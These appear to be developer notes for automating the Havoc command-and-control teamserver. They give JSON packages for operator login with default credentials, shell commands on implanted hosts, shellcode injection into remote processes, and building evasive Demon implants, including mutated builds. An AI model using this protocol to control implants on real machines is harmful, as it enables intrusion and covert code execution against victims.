# Havoc teamserver API interaction notes

Havoc's teamserver (Go/Gin + gorilla/websocket) exposes one operator WebSocket
endpoint; there is no separate REST API. The GUI client and this plugin speak
the same JSON "package" protocol.

| Step | Endpoint / package | Auth |
| --- | --- | --- |
| Connect | `wss://<host>:<port>/havoc/` (TLS, self-signed by default) | WebSocket upgrade |
| Login | Binary JSON package: `Head.Event = 0x1`, `Body.SubEvent = 0x3`, `Info = {User, Password}` | Password is `sha3_256(password).hexdigest()`; `Head.User` is the profile operator name |
| Login result | `Event = 0x1`, `SubEvent = 0x1` (success) or `0x2` (error, `Info.Message`) | — |
| Snapshot | Immediately after auth, server replays its event list and emits `Session.NewSession` (`Event=0x7, SubEvent=0x1`) for every active agent | — |
| Session events | `Event=0x7`, `SubEvent=1` new session, `SubEvent=5` mark dead/alive (`Info.AgentID`, `Info.Marked`), `SubEvent=2` remove | — |
| Send command | `Event=0x7`, `SubEvent=0x3`, `Info={TaskID, CommandLine, DemonID, CommandID, ProcCommand, Args}` | Authenticated operator |
| Command output | `Event=0x7`, `SubEvent=0x4`, `Info={DemonID, CommandID, Output}` where `Output` is base64 JSON (`Type`, `Message`, `Output`, `MiscType`, `MiscData`) | — |
| Build request | `Event=0x5` (Gate), `SubEvent=0x2` (Stageless), `Head.OneTime="true"`, `Info={AgentType:"Demon", Listener, Arch, Format, Config}` | Authenticated operator |
| Build response | `Event=0x5`, `SubEvent=0x2`: console messages `{MessageType, Message}` then `{PayloadArray: base64, Format, FileName}` | — |

## Login package

```json
{
  "Head": {"Event": 1, "User": "5pider", "Time": "17/12/2026 20:00:00", "OneTime": ""},
  "Body": {"SubEvent": 3, "Info": {"User": "5pider", "Password": "<sha3-256 hex>"}}
}
```

The password hash matches the Havoc client's
`QCryptographicHash::hash(password, SHA3_256).toHex()`. The server checks
`Head.User` against the profile (`data/havoc.yaotl` default has `5pider` and
`Neo`, both with `password1234`) and also logs `Info.User` in the chat event.
Only one authenticated connection per username is allowed at a time
(`User already exits` otherwise), so the plugin closes its socket after each
functionality snapshot/wait cycle and the build tool waits briefly after
closing.

## Session summary

`Session.NewSession` `Info` fields used by the plugin:
`NameID` (agent hex ID), `Hostname`, `Username`, `DomainName`, `ExternalIP`,
`InternalIP`, `ProcessName`, `ProcessPID`, `ProcessPPID`, `ProcessArch`,
`OSVersion`, `OSArch`, `Elevated`, `Listener`, `SleepDelay`, `SleepJitter`,
`FirstCallIn`, `LastCallIn`, `Active`. `Encryption` (`AESKey`/`AESIv`) is
deliberately omitted from the returned summary. The server currently sets
`Listener` to `"null"` in the new-session event; callback plugin users should
not rely on it for filtering.

## Shell command

The Havoc client's `shell <cmd...>` command spawns a piped process through the
Demon `proc create` command:

```json
{
  "Head": {"Event": 7, "User": "5pider", "Time": "...", "OneTime": ""},
  "Body": {
    "SubEvent": 3,
    "Info": {
      "TaskID": "A1B2C3D4",
      "CommandLine": "shell tasklist.exe",
      "DemonID": "deadbeef",
      "CommandID": "4112",
      "ProcCommand": "4",
      "Args": "0;FALSE;TRUE;c:\\windows\\system32\\cmd.exe;<base64('/c tasklist.exe')>"
    }
  }
}
```

`CommandID` `4112` is `DEMON_COMMAND_PROC` (`0x1010`) and `ProcCommand` `4` is
`proc create`. Output chunks arrive as `Session.Output` events with
`CommandID="128"` (`HAVOC_CONSOLE_MESSAGE`) and base64 JSON payloads whose
`Output` field contains the process stdout. When the piped process exits the
agent sends `DEMON_COMMAND_JOB_DIED`; the teamserver forwards an empty `{}`
console payload that marks command completion.

## Shellcode injection

`shellcode inject x64 <pid> <file>` sends a `Session.SendCommand` package with
`CommandID` `24` (`COMMAND_INJECT_SHELLCODE`):

```json
{
  "Head": {"Event": 7, "User": "5pider", "Time": "...", "OneTime": ""},
  "Body": {
    "SubEvent": 3,
    "Info": {
      "TaskID": "A1B2C3D4",
      "DemonID": "deadbeef",
      "CommandLine": "shellcode inject x64 4321 /path/to/shellcode.bin",
      "CommandID": "24",
      "Way": "Inject",
      "Technique": "default",
      "Binary": "<base64 shellcode>",
      "Arguments": "",
      "PID": "4321",
      "Arch": "x64"
    }
  }
}
```

The plugin reads the shellcode file locally. When the target is a process name
rather than a numeric PID, it first sends `proc grep <name>` (`CommandID`
`4112` / `0x1010`, `ProcCommand` `3`) and parses the `Process Name` /
`Process ID` / `Process Arch` blocks from the returned console output. The
teamserver replies with `Successful injected shellcode` on success or an
`Error` console message on failure.

## Build request

The teamserver builds Demon from `<server-cwd>/payloads/Demon`, using the
profile's `Server.Build` compiler paths (`x86_64-w64-mingw32-gcc`, `nasm`). It
embeds the listener's HTTP/HTTPS configuration and Demon config bytes from the
`Config` JSON. `agent_compile.py` sends the same config object as the client's
payload dialog (`Sleep`, `Jitter`, `Indirect Syscall`, `Sleep Technique`,
`Sleep Jmp Gadget`, `Stack Duplication`, `Proxy Loading`, `Amsi/Etw Patch`,
and the nested `Injection` object with `Alloc`, `Execute`, `Spawn64`, `Spawn32`).

Example build package:

```json
{
  "Head": {"Event": 5, "User": "5pider", "Time": "...", "OneTime": "true"},
  "Body": {
    "SubEvent": 2,
    "Info": {
      "AgentType": "Demon",
      "Listener": "testing",
      "Arch": "x64",
      "Format": "Windows Exe",
      "Config": "{\"Sleep\":\"2\",\"Jitter\":\"0\",...}"
    }
  }
}
```

Before sending the request, `agent_compile.py` verifies the listener from the
server's replayed `Listener.Add` event (`Event=0x2, SubEvent=0x1`) and requires
its `Status` to be `Online`. For MutaGen-ICE candidate builds, `--source`
syncs the worktree's `payloads/Demon` into the running teamserver's
`payloads/Demon` directory and restores the original tree after the build; the
server-side `utils.GetTeamserverPath()` uses its process cwd for the source
path, hence the sync is required for source edits to be compiled.
